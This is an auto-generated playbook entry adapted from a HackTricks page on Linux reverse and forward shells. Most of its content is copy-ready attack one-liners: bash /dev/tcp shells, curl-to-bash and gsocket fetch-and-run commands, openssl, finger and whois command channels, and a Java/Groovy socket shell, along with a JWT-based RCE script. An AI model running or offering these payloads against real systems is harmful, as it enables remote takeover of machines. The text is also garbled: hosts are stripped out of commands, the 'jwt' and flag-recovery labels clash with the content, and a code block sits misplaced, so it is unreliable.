# Shells - Linux

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AAF0803DEAF6513C`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/shells/linux.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/shells/linux.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

Once you get a reverse shell read this page to obtain a full TTY.

## Concept

Once you get a reverse shell read this page to obtain a full TTY.

## Objective

Reproduce the documented solution for Shells - Linux and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bash | sh
- Forward Shell
- gsocket
- Whois

## Tools

burpsuite, curl, wget, netcat, socat, python, file, openssl, git, whois

## Phases

### analysis: Bash | sh

Don't forget to check with other shells: sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh, and bash.

```bash
curl https://reverse-shell.sh/{target_ip}:3000 | bash
bash -i >& /dev/tcp// 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0/dev/tcp//; sh &196 2>&196
exec 5<>/dev/tcp//; while read line 0&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/{target_ip}/9091
#after getting the previous shell to get the output to execute
exec >&0
```

### exploitation: Forward Shell

When dealing with a Remote Code Execution (RCE) vulnerability within a Linux-based web application, achieving a reverse shell might be obstructed by network defenses like iptables rules or intricate packet filtering mechanisms. In such constrained environments, an alternative approach involves establishing a PTY (Pseudo Terminal) shell to interact with the compromised system more effectively. A recommended tool for this purpose is toboggan, which simplifies interaction with the target environmen

```bash
toboggan -m nix.py -i
```

**Expected:** import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = <REDACTED_SECRET>
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text

### analysis: gsocket

Check it in https://www.gsocket.io/deploy/

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

### analysis: Whois

Attacker To send the command write it down, press enter and press CTRL+D (to stop STDIN) Victim

```bash
while true; do nc -l ; done
```

### analysis: Whois (command 2)

Attacker To send the command write it down, press enter and press CTRL+D (to stop STDIN) Victim

```bash
export X=Connected; while true; do X=`eval $(whois -h  -p  "Output: $X")`; sleep 1; done
```

### analysis: OpenSSL

The Attacker (Kali) The Victim

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port  #Here you will be able to introduce the commands
openssl s_server -quiet -key key.pem -cert cert.pem -port  #Here yo will be able to get the response
```

### analysis: OpenSSL (command 2)

The Attacker (Kali) The Victim

```bash
#Linux
openssl s_client -quiet -connect :|/bin/bash|openssl s_client -quiet -connect :

#Windows
openssl.exe s_client -quiet -connect :|cmd.exe|openssl s_client -quiet -connect :
```

### analysis: Finger

Attacker To send the command write it down, press enter and press CTRL+D (to stop STDIN) Victim

```bash
while true; do nc -l 79; done
```

### analysis: Finger (command 2)

Attacker To send the command write it down, press enter and press CTRL+D (to stop STDIN) Victim

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@ 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@ 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

### analysis: Xterm

This will try to connect to your system at port 6001: To catch the reverse shell you can use (which will listen in port 6001):

```bash
xterm -display {target_ip}:1
```

### analysis: Xterm (command 2)

This will try to connect to your system at port 6001: To catch the reverse shell you can use (which will listen in port 6001):

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

### analysis: Groovy

by frohoff NOTE: Java reverse shell also work for Groovy

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/shells/linux.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/shells/linux.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
